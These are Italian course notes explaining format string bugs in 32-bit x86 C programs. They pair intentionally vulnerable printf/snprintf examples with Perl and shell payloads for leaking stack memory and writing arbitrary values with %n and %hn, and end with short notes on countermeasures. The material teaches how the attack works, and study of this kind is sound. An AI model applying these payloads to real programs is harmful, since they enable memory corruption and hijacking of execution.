# Format String bugs
| [Torna su](/binary-vulnerabilities/README.md)|
|------------------------------|
> **Prerequisiti**
>
> [Assunzioni del corso](/Assumptions.md)
>
> [Assembly x86](/x86/x86_ISA.md)
> 
> [ABI](/x86/x86_ABI.md)
> 
> [Binari ELF](/x86/abi/ELFs.md)
>
> [Chiamata di funzione _cdecl](/x86/abi/FunctionCall.md)
>
> [Debugging](/x86/Debugging.md)
>
> [Buffer overflows](./StackSmashing.md)

## Introduzione

La **Format String** è la stringa che definisce come formattare un output che include delle variabili (un output "variabilizzato"): nell'esempio sotto, "%x %d AAA\n" è la format string:
```
#include <stdio.h>
void main () {
int i = 10;
printf("%x %d AAA\n", i, i);
}
```
L'elenco dei **segnaposto** è il seguente:
- `%d` o `%i` decimale
- `%u` decimal senza segno
- `%o` unsigned octal, numero composto solo da cifre da 0 a 7 e non può essere negativo
- `%X` o `%x` esadecimale senza segno
- `%c` carattere
- `%s` stringa (char*), stampa finché non trova \0

La format string è usata in tutte le funzioni di stampa, quindi oltre `printf` anche `fprintf`, `sprintf`, `snprintf`...

Consideriamo (ma vale anche per tutte le altre funzioni di print) la funzione `snprint`, progettata appunto per non essere vulnerabile ai buffer overflows:
> snprintf(char *BUFFER_IN_CUI_STAMPARE, size_t SIZE_DEL_BUFFER, const char *FORMAT_STRING, arg1, arg2, ...)

Durante l'esecuzione, il comportamento usuale è quello della classica chiamata di funzione: i parametri vengono pushati sullo stack da destra a sinistra e viene eseguita la chiamata. Quindi lo stack sarà come segue:
```
snprintf(buf, 250, "%i %i %i", a, b, c);
```
```
INDIRIZZI ALTI

|----------------------| 
|          c           | %i
|----------------------| 
|          b           | %i
|----------------------| 
|          a           | %i
|----------------------|
|      *"%i %i %i"     |
|----------------------|
|         250          |
|----------------------|
|         *buf         |
|----------------------| 

INDIRIZZI BASSI
```
In questo esempio, è stata dichiarata una format string con 3 argomenti, quindi `snprintf` si aspetta 3 valori interi sullo stack, e infatti leggerà questi.

Vediamo ora:
```
snprintf(buf, 250, "%x %x %x");
```
```
INDIRIZZI ALTI

|----------------------| 
|          roba        | %x
|----------------------| 
|          roba        | %x
|----------------------| 
|          roba        | %x
|----------------------|
|      *"%x %x %x"     |
|----------------------|
|         250          |
|----------------------|
|         *buf         |
|----------------------| 

INDIRIZZI BASSI
```
Anche in questo esempio `snprintf` andrà a leggere i 3 argomenti pushati sullo stack (per via di come è definita la format string), peccato che questi siano il contenuto di quello che già c'era sullo stack! Di fatto stiamo printando il contenuto attuale dello stack (printando in esadecimale abbiamo esattamente il contenuto della memoria).

> **Nota bene**: qual è la posizione di buffer? **_Dipende dal programma_**: .data, .bss, stack o heap

> **Nota bene**: qual è la posizione della format string? **_Dipende dal programma_**:
> - se viene dichiarata come stringa letterale nel codice: .rodata
> - se viene dichiarata come contenuto di una variabile locale: stack
> - se viene passata come input di una scanf per essere salvata come variabile locale: stack
> - se viene passata tramite argv[]: stack, nella parte finale (indirizzi alti) caricata a runtime
> - se viene dichiarata come variabile globale: .data

## Leggere lo stack
Consideriamo il codice:
```
//vuln.c
#include <stdio.h>

int main (int argc, char* argv[]) {
        printf(argv[1]);
        return 0;
}

```
La format string è sullo stack (parte alta). Possiamo passare a questo codice una format string che vada a leggere "indietro sullo stack" finché non ritroviamo la format string stessa! (instanziata all'inizio in argv[]) riconoscendola come flag:
```
$ ./vuln "AAAA %x %x ... %x"
buffer: AAAA b7ff0ae0 b7ffddfd ... 41414141
# senso di lettura: indirizzi bassi --> indirizzi alti
# 41414141 è AAAA in esadecimale
```
Ho messo tanti segnaposto quanti ne bastano per raggiungere la format string salvata sullo stack (che riconosco dal valore esadecimale). Ho di fatto stampato tutto lo stato dello stack. Graficamente:
```
INDIRIZZI ALTI

|----------------------| 
|        %x%x%x%x      | 
|----------------------| <--------------| qua, cosi che stampi anche 41414141
|          AAAA        |                |
|----------------------| <-------|      |
|          roba        | %x      |      |
|----------------------|         |      |
|          ...         |         |      |
|----------------------|         |      | fino a
|          roba        | %x      |      |
|----------------------|         |      |
|          roba        | %x      |      |  
|----------------------|         |      | lettura da qua
| *"AAAA %x %x ... %x" |         |      
|----------------------|---------|

INDIRIZZI BASSI
```
Un metodo piu efficace è usare il segnaposto `%N$x` (**_stampa solo la N variabile nel formato `%x`_**) (è proprio parte del C):
```
$ ./vuln "%x %x %x"
b7ff0590 804849b b7fd5ff4

$ ./vuln "%3\$x" 
b7fd5ff4
```
Infine, con un semplice bash script possiamo migliorare la lettura:
```
$ for i in $(seq 1 150); do   echo -e "$i $(./vuln.c.o "AAAB %${i}\$x")"; done

1 AAAB f7fa4e34
2 AAAB 0
3 AAAB f7d98cb9
4 AAAB 2
...
146 AAAB 41006f2e
147 AAAB 20424141
...
```
Nelle righe 146-147, troviamo il flag:

> 146 AAAB **41**006f2e
>
> 147 AAAB 20**424141**
>
> ricorda che **x86 è little endian** e stai leggendo lo stack **dal basso verso l'alto**.

Possiamo usare questa tecnica per fare information leakage e cercare informazioni rilevanti in memoria.

## Scrivere sullo stack
Consideriamo ora il segnaposto `%n`: 
> scrive, all'indirizzo fornito com argomento, il numero di caratteri stampati dalla `printf`. Il numero di caratteri **è quello stampato**, non quello della format string
```
int target;
printf("AAAAA", &target);
//target == 5
```

Torniamo al codice sopra: se lanciamo di nuovo l'esecuzione dandogli come argomento una format string contenente `%n`;
```
$ ./vuln.o "AAAA %x %x %x"
AAAA F7FA4E34 0 F7D98CB9h

$ ./vuln.c.o "AAAA %x %n %x"
Segmentation fault (core dumped)
```
L'idea non è a caso: con `%n` è stata tentata la scrittura di un valore (il numero di caratteri stampati) all'indirizzo 0 (il valore letto dallo stack e interpretato dal segnaposto `%n`).

Come exploitare questo comportamento?
1. mettere sullo stack l'indirizzo della **cella target** da modificare
2. usare `%x` e `%N\$x` per trovare **dove si trova** questo indirizzo
3. data N la posizione (dell'indirizzo) trovata al punto 2, usare `%N\$n` per caricare un valore nella cella target (mi spiego meglio: sai che l'indirizzo target è stato salvato ad una certa posizione N, usando `\n` vai a caricare il count di tutto quello che hai stampato all'interno proprio di quell'indirizzo).
   Ok, spiegato così so già che tra 5 minuti me lo dimentico, serve uno schema. Torniamo qua:
   ```
        INDIRIZZI ALTI
        
                |----------------------| 
                |        %x%x%x%x      | 
                |----------------------| 
                |          AAAA        | numero N               
        |------>|----------------------| 
        |       |          robaN-1     | %x, numero N-1     
        |       |----------------------|         
        |       |          ...         |         
        |       |----------------------|         
        |       |          roba2       | %x, numero 2      
        |       |----------------------|         
        |       |          roba1       | %x, numero 1    
        |       |----------------------|         
        --------| *"AAAA %x %x ... %x" |             
                |----------------------|

        INDIRIZZI BASSI
    ```
   Se lancio il comando `$ ./vuln "AAAA %3\$x"` stampo roba1, se lancio `$ ./vuln "AAAA %2\$x"` stampo roba2, se lancio `$ ./vuln "AAAA %N-1\$x"` stampo robaN-1 
   > Ricorda: funziona uguale anche senza AAAA, cioè AAAA serve solo come flag, e ovviamente essendo parte della format string che usiamo per stampare i valori esadecimali viene stampata anche AAAA
   > 
   Ora arriviamo a `$ ./vuln "AAAA %N\$x"`, che stampa AAAA (sperando sia allineata, altrimenti basta aggiungere qualche altro carattere, esempio "AAAA00 %N+1\$x" in modo che le quattro AAAA vengano "spinte" piu in alto sullo stack ma siano esattamente allineate secondo il giusto offset).
   > Ricorda: lo stack, come tutta la memoria, è indirizzata al byte, ma noi stiamo interpretando questi come indirizzi di registri da 4 byte: è il modo in cui la stiamo usando noi.
   >
   > Inoltre, ricorda che x86 è Little Endian
5. Trovato N, se lanciamo `$ ./vuln "AAAA %N\$n"` non stiamo piu stampando con `\x`, ma stiamo prendendo AAAA come fosse un indirizzo di memoria e andiamo a mettere dentro esso il numero di caratteri stampanti dalla funzione printf. Immagina ora che AAAA sia un indirizzo di memoria valido: stiamo caricando direttamente in 0x41414141 (AAAA) un valore!

### Domanda 1: in pratica, come scrivere un indirizzo sullo stack usando solo una format string? Fin'ora l'unica cosa che abbiamo scritto è AAAA
Per facilitarci, useremo ~Python~ Perl per generare caratteri non printabili:
```
$ ./vuln "$(perl -e 'print "AAAA%1\$n" ')"
```
> Nelle slides del corso, si fa riferimento all'utilizzo di Python:
>```
> $ ./vuln "`python -c 'print "AAAA%2\$n"'`"
>
> // In Linux, quando scrivi $comando1 "argomento `comando2`" è come se stessi scrivendo
> // $comando1 "argomento output comando2"
> // - -c : esegue direttamente l'istruzione (senza sorgente)
> // - print : stampa caratteri
>  
> ```
> Il supporto a python2 è stato interrotto nel 2020 (questa versione di python). Ma usando python3:
> ```
> $ ./vuln "`python3 -c 'print("AAAA %3$n ")'`"
> // In Linux, quando scrivi $comando1 "argomento `comando2`" è come se stessi scrivendo
> // $comando1 "argomento output comando2"
> ```
> il comando sopra NON GENERA raw bytes, bensì caratteri Unicode che vengono interpretati, di conseguenza cambia il valore dell'indirizzo. Facciamo che usiamo perl, che stampa bytes
> grezzi esattamente come li abbiamo definiti.

Quindi, per stampare lo specifico **indirizzo target 0xBFFFFF6CC** (ad esempio):
```
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF %1\$n" ')"
```
### Domanda 2: come troviamo il target sullo stack?
La risposta è: dipende dalla funzione di stampa che stiamo cercando di exploitare. Continuiamo ad usare l'eseguibile vuln, che usa `printf()`: come già descritto sopra, possiamo cercare l'indirizzo target usando il `for` o istruzioni usate sopra per stampare offset per offset. Ad esempio:
```
...
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF %150\$x "')"
▒▒▒▒ fff6cc00
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF %151\$x "')"
▒▒▒▒ 312520bf
...
```
Mh, l'indirizzo lo abbiamo trovato ma non è allineato, la situazione al momento è questa:
```
INDIRIZZI ALTI

        |-------------------------------| 
        |        %x%x%x%x               | 
        |-------------------------------| 
        |       \31\25\20\bf            | %x, numero 151               
|------>|-------------------------------| 
|       |       \ff\f6\cc\00            | %x, numero 150     
|------>|-------------------------------|         
|       |          ...                  | altre 149 celle            
|       |-------------------------------|         
--------| *"\xCC\xF6\xFF\xBF %151\$x "  |          
        |-------------------------------|

INDIRIZZI BASSI
```
Aggiungiamo un carattere a caso in coda in modo shiftare tutto verso il basso di 1 byte (la stringa è più grande, occupa più spazio quindi viene allocato un pezzo di stack in più per essa verso il basso):
```
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF\01 %151\$x "')"
▒▒▒▒ 31252001
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF\01 %150\$x "')"
▒▒▒▒ bffff6cc 
```
```
INDIRIZZI ALTI

        |-------------------------------| 
        |        %x%x%x%x               | 
        |-------------------------------| 
        |       \31\25\20\01            | %x, numero 151               
|------>|-------------------------------| 
|       |       \bf\ff\f6\cc\           | %x, numero 150     
|------>|-------------------------------|         
|       |          ...                  | altre 149 celle            
|       |-------------------------------|         
--------| *"\xCC\xF6\xFF\xBF %151\$x "  |          
        |-------------------------------|

INDIRIZZI BASSI
```
Perfetto! ora se lanciamo:
```
$ ./vuln "$(perl -e 'print "\xCC\xF6\xFF\xBF\01 %150\$n "')"
Segmentation fault (core dumped)
$ sudo dmesg
...
[65942.587715] vuln[104423]: segfault at bffff6cc ip 00000000f7dd418f sp 00000000ffffc370 
error 6 in libc.so.6[f7d97000+187000] likely on CPU 1 (core 1, socket 0)
...
```
è stata tentata un'operazione di upload all'indirizzo target!
> **Nota bene**: error 6 nei log di dmesg significa PROT_WRITE su una pagina senza permesso di scrittura.

### Domanda 3: ok, ma questo metodo è davvero scomodo. Non posso posizionare target dove voglio così che sono più comodo nel recuperarlo?
Torniamo a considerare la funzione `snprintf` descritta in precedenza, e consideriamo il seguente codice:
```
//vuln3.c
#include <stdio.h> 

void test(char *arg) {

        char buf[256];
        snprintf(buf, 250, arg);
        printf("buffer: %s\n", buf);

}

int main (int argc, char* argv[]) {

        test(argv[1]);
        return 0;

}

```
Cosa fa: 
1. riceve la format string come argomento (quindi la format string sarà sempre all'interno di argv[1])
2. (chiama `test` e passa *arg == *"format string", viene allocato buf)
3. `snprintf` stampa dentro buffer. Quindi prima che venga eseguita, la situazione sullo stack è quella nota:
   ```
        INDIRIZZI ALTI
        
                |----------------------| 
                |        %x%x%x%x      | 
                |----------------------| 
                |          AAAA        | numero N               
        |------>|----------------------| 
        |       |          robaN-1     | %x, numero N-1     
        |       |----------------------|         
        |       |          ...         |         
        |       |----------------------|         
        |       |          buf[4-7]    | %x, numero 2      
        |       |----------------------|         
        |       |          buf[0-3]    | %x, numero 1    
        |       |----------------------|         
        --------| *"AAAA %x %x ... %x" |             
                |----------------------|
                |         250          |
                |----------------------|
                |         *buf         |
                |----------------------| 
        
        INDIRIZZI BASSI
    ```
4. per come è definita la format string, dovrebbero esserci degli args che però non sono stati forniti a `snprintf`. Quindi `snprintf` inizia a stampare "AAAA" dentro buffer e poi stampa (a causa dei vari `%x`) tutto quello che trova _sopra_, sullo stack:
   ```
        INDIRIZZI ALTI
        
                |----------------------| 
                |        %x%x%x%x      | 
                |----------------------| 
                |          AAAA        | numero N               
        |------>|----------------------| 
        |       |          robaN-1     | %x, numero N-1     
        |       |----------------------|         
        |       |          ...         |         
        |       |----------------------|         
        |       |       0 o altra roba |  buf[4-7]  e %x, numero 2  (qui sta per scrivere la lettura di buf[0-3]!   
        |       |----------------------|         
        |       |         AAAA         |  buf[0-3]  e %x, numero 1  (appena scritto!)  
        |       |----------------------|         
        --------| *"AAAA %x %x ... %x" |             
                |----------------------|
                |         250          |
                |----------------------|
                |         *buf         |
                |----------------------| 
        
        INDIRIZZI BASSI
   ```
   quindi il risultato è che abbiamo scritto AAAA nel buffer (che è allocato apppena sopra il puntatore *arg pushato sullo stack per la chiamata a `snprintf`) e in più stiamo subito rileggendo AAAA stesso usando i segnaposto `%x`!
5. trovo il punto sopra molto rognoso, quindi facciamo che metto qui _come si dovrebbe comportare_ la chiamata a `snprintf`: se fosse l'usuale `snprintf(buf, 250, "AAAA %x %x", arg_a, arg_b);` lo stack sarebbe così:
    ```
        INDIRIZZI ALTI
        
                |----------------------| 
                |        %x%x...       | 
                |----------------------| 
                |          AAAA        |               
        |------>|----------------------|
        |       |         ...          |
        |       |----------------------|  
        |       |         buf[0-3]     |
        |       |----------------------|         
        |       |          buf[0-3]    |         
        |       |----------------------|         
        |       |         arg_b        |    
        |       |----------------------|         
        |       |         arg_a        |     
        |       |----------------------|         
        --------| *"AAAA %x %x"        |             
                |----------------------|
                |         250          |
                |----------------------|
                |         *buf         |
                |----------------------| 
        
        INDIRIZZI BASSI
    ```
    quindi in buf verrebbo scritto AAAA, il valore letto di arg_a come esadecimale e il valore arg_b come esadecimale. Ma nel caso al punto 4, quelle celle non ci sono! quindi la format string fa interpretare AAAA (che già è stato stampato, in quanto comunque stiamo parlando di una print, dentro buf) come primo argomento passato.
   In estrema sintesi, possiamo dire che `snprintf(buf, 250, "AAAA %x %x %x");` si "autolegge" la prima parte della format string in quanto mentre sta stampando legge il luogo di memoria dove sta stampando!

Ok, uff, ma perché sta roba è utile? Se lancio:
```
$ ./vuln3 "AAAA %X %X %X %x"
buffer: AAAA 41414141 34313420 34313431 34332031
```
Eccola lì, comoda all'inizio! La prima AAAA è effetivamente la printf del contenuto del buffer, mentre 41414141 è la printf del secondo valore nel buffer che non è altro che il primo valore letto come esadecimale nel momento in cui snprintf ci stava scrivendo in quel buffer (snprintf stava scrivendo quello che stava leggendo). Quindi ancora se lancio:
```
$ ./vuln3 "$(perl -e 'print "\xCC\xF6\xFF\xBF %x %X %x %x "')"
buffer: ▒▒▒▒ bffff6cc 66666220 63366666 36362063
```
ho il mio target 0xBFFFF6CC comodo all'inizio! (preceduto infatti dalla stampa dei raw bytes che sono stati scritti da snprintf). E se al posto di `%x` usi `%n`:
```
$ ./vuln3 "$(perl -e 'print "\xCC\xF6\xFF\xBF %5c %1\$x "')"
buffer: ▒▒▒▒     ▒ bffff6cc
$ ./vuln3 "$(perl -e 'print "\xCC\xF6\xFF\xBF %5c %1\$n "')"
Segmentation fault (core dumped)
$ sudo dmesg
[ 2636.663668] vuln3[15942]: segfault at bffff6cc ip 00000000f7dd418f sp 00000000ffffc288
error 6 in libc.so.6[f7d97000+187000] likely on CPU 0 (core 0, socket 0)
```

### Domanda 4: con %n possiamo scrivere solo il numero di caratteri che abbiamo stampato fin'ora. Come possiamo quindi stampare un numero arbitrario a nostra scelta?
Useremo il segnaposto `%c` e la _minimum field width_: in pratica con il comando:
```
printf("|%050c|\n", 0x44);
```
otteniamo la stringa `|0000000000000000000000000000000000000000000000000D|`
> Sintassi format string `"%050c"`:
> - % : inizio della specifica
> - 0 : flag usato per il padding (in questo caso mette 50 0. Potrebbe anche essere un semplice spazio)
> - 50 : il numero di flag (la cosiddetta _field width_, larghezza di campo)
> - c: carattere di conversione, il terminatore del padding. In questo caso è 0x44, cioè D in hex.

Quindi di base l'idea è che per caricare un valore in target devo stampare una stringa con _**tanti caratteri tali che il loro numero totale sia il valore stesso**_ da caricare. Voglio caricare 1000 in target? L'output generato deve essere lungo 1000 caratteri in totale.

#### Esempio con vuln.c
Se lancio `$ ./vuln "$(perl -e 'print "%1000c\xCC\xF6\xFF\xBF\01%150\$n"')"` quello che sto facendo è "carica 1005 dentro 0xBFFFFF6CC"
```
" %1000c   \xCC   \xF6   \xFF   \xBF   \01           %150\$n "
 |------| |----| |----| |----| |----| |---|
   1000     +1     +1     +1     +1    +1    = 1005
```
> I 1000 caratteri li ho messi "prima" in modo da non postare target dalla sua posizione nello spazio sullo stack allocato ad argv[], così %150\$n punta proprio al target definito prima.

#### Esempio con vuln3.c
Quello che sto facendo è "carica 1004 dentro 0xBFFFFF6CC"
```
$ ./vuln3 "$(perl -e 'print "\xCC\xF6\xFF\xBF%1000c%1\$x"')" 
```
Da questo esempio si vede anche quanto è comodo il trucco usato da vuln3.c! Niente allineamenti, niente calcoli, solo diretta stampa del numero di caratteri.

### Domanda 5: ok, belissimo, ma così posso stampare solo valori "non troppo grandi". Di fatto un indirizzo è un numero dell'ordine dei milioni
Scrivere un indirizzo a 32 bit equivale a scrivere 2 words (16 + 16 bit). Possiamo farlo con due operazioni, scrivendo prima in **target** la word più in basso sullo stack (quindi i 16 MSB dell'indirizzo) e poi in **target + 2B** la word più in alto (i 16 LSB). Queste due scritture però dobbiamo farle con la stessa format string. Ci serve quindi:
- gli indirizzi target e target + 2B (2 indirizzi da 1 word ciascuno (16 bit), quindi due indirizzi distanti l'uno dall'altro 2 byte, ma consecutivi che formino uno da 32 bit (4 byte))
- la posizone (%POS\$n) dove abbiamo salvato target e target+2 (per comodità appena sopra)
Vediamo passo passo:
1. posizionare gli indirizzi target sullo stack come visto fin'ora
2. trovare la loro posizione come visto fin'ora
   ```
   INDIRIZZI ALTI
   |----------------------|
   |        target+2      | posizione N+1
   |----------------------|
   |        target        | posizione N
   |----------------------|
   INDIRIZZI ALTI
   ```
   in tutto questo ricorda sempre che la memoria è indirizzata al byte, ma noi la visualiziamo (per nostra convenzione) indirizzata a 4 byte. Quindi visivamente in target verrano caricati i valori così:
   ```
   INDIRIZZI ALTI
   |----------------------|
   | *target+2 | *target  | indirizzo target2 | indirizzo target1
   |----------------------|
   INDIRIZZI ALTI
   ```
   usando `%N\$x` printiamo target1 e `%N+1\$x` target2 (entambi in hex). 
3. supponiamo che negli indirizzi target vogliamo **scrivere il valore** 0x45434241: in memoria dovrebbe essere scritto così per essere poi letto correttamente:
   ```
   INDIRIZZI ALTI
   |----------------------|
   |    \x41\x42\x43\x45  | 
   |----------------------|
   INDIRIZZI BASSI
   ```
   quindi per prima cosa **dobbiamo scrivere 0x4241 in target+2**
4. seconda cosa da fare: **scrivere 0x4545 in target**
Graficamente, supponendo che l'indirizzo target sia 0xBFFFF6CC:
```
INDIRIZZI ALTI
|----------------------|
| 0xBFFFF6CE(target +2)| posizione N+1
|----------------------|
|      0xBFFFF6CC      | posizione N
|----------------------|
INDIRIZZI BASSI

INDIRIZZI ALTI
         <--- verso di lettura
        0xBFFFF6CE | 0xBFFFF6CC
        |----------------------|
        |  45 43   | 42 42     | 
        |----------------------|
+4 byte <--- verso di scrittura  +0 byte

INDIRIZZI BASSI
```
Quindi, la format string sarà:
- 0x4241: in decimale questo è 16961
- 0x4543: in decimale è 17731, ma è la parte più "a destra"/"in alto", quindi quella che scriviamo per seconda: quindi scriveremo tutto quello che abbiamo scritto fin'ora + quello che serve per scrivere 17731 (tra poco sarà più chiaro)
  quindi 17731-16961 = 770
- nella format string però dobbiamo prima di tutto scrivere i due target address: 2 word * 2 indirizzi = 8 byte gia scritti, e questi vengono contati da `%n`, quindo dobbiamo sottrarre a 16961 - 8 = 16953
Finalmente abbiamo la format string: **"\cc\xf6\xff\xbf\xce\xf6\xff\xbf%16953c%N\$n%00770c%N+1\$n"**
```
\cc\xf6\xff\xbf   \xce\xf6\xff\xbf   %16953c    %N\$n    %00770c     %N+1\$n
_______________| |_______________|  |_______|  |_____|  |_______|  |________|
target1 (4B)       target2(4B)          |         |          |          |
                                     stampa     salva       +770         in *(posizione N+1)-> target2
                                     16953      numero
                                    caratteri     car. stampanti finora
                                   + 8           in *(posizione N)-> target1
                                 precedenti     

```
#### La questione indirizzi di memoria
Ricapitoliamo:
- abbiamo una memoria indirizzata al byte, dove +1 byte porta all'indirizzo successivo
- gli indirizzi di memoria sono a 32 bit
Quindi seppur di fatto stiamo caricando 16 bit per volta, comunque stiamo caricando 2 valori dentro 2 indirizzi distinti da 32 bit (semplicemente distanti uno dall'altro 16 bit). La situazione che si delinea è questa:
```
fase 1: siamo alla stampa in 0xBFFFF6CC

0xBFFFF6CE | 0xBFFFF6CC
|----------------------|
|  00 00   | 42 42     | 
|----------------------|

fase 2: stampa in 0xBFFFF6CE

0xBFFFF6D3 | 0xBFFFF6D0
|----------------------|
|          | 00 00     | 
|----------------------|
|  45 43   | 42 42     | 
|----------------------|
0xBFFFF6CE | 0xBFFFF6CC
```
questo perché `%n` carica il valore dei caratteri contati come long int a 32 bit. Per evitare di corrompere 0xBFFFF6D0: **"\cc\xf6\xff\xbf\xce\xf6\xff\xbf%16953c%N\$n%00770c%N+1\$hn"** (`%hn` è short int, per 42 41 in realtà è indifferente).

### Domanda 6: ok, ma rimane ancora un problema: il conto dei caratteri è incrementale, e il conto coincide con il valore da caricare: se invece di 0x45434241 avessi dovuto caricare 0x42414543 (0x4241 < 0x4543 )? Non posso tornare indietro
Esatto, quindi la soluzione è semplicemente scambiare la posizione degli indirizzi target all'inizio della forma string: così carichiamo prima il valore più piccolo "in alto" e poi carichiamo il valore più piccolo "in basso", sempre usando `%hn`: "**\xce**\xf6\xff\xbf **\xcc**\xf6\xff\xbf%16953c%N\$n%00770c%N+1\$hn".

Si usa il termine **swap** (e si fa appunto in tutti i casi in cui 0xMSB < 0xLSB).

## Contromisure
- di base le [stesse viste anche per i buffer overflows](./Mitigations.md) (stiamo comunque parlando di proteggere la memoria).
- Warnings in fase di compilazione.
- versioni recenti di libc che contano gli argomenti passati e verificano che ci sia lo stesso numero di segnaposto.
  
## Conclusioni
A livello concettuale, questi bugs non sono specifici di alcune funzioni di stampa ma sono una conseguenza intrinseca di queste. Questo perché le funzioni i seguenti fattori per definizione:
- sono **funzioni variadiche**, cioè ricevono un numero variabile di parametri, e questi sono risolti a runtime, non in fase di compilazione.
- il meccanismo dei segnaposti, per definizione, permetta sia la lettura ma soprattutto **la scrittura in posizione arbitrarie**
- sono controllabili in **user mode**, e in tae modalità si definiscono le format strings che possono esprimere contatori, scritture condizionali dove si preferisce, letture e operazioni aritmetiche: **le funzioni di stampa hanno comportamento Turing completo**

---
Fonti:
- Slides e lezioni del corso
- [La mia figuraccia su StackOverflow](https://stackoverflow.com/questions/79729278/trying-to-exploit-the-stack-content-with-a-format-string-but-i-cant-understand/79729904?noredirect=1#comment140654303_79729904)




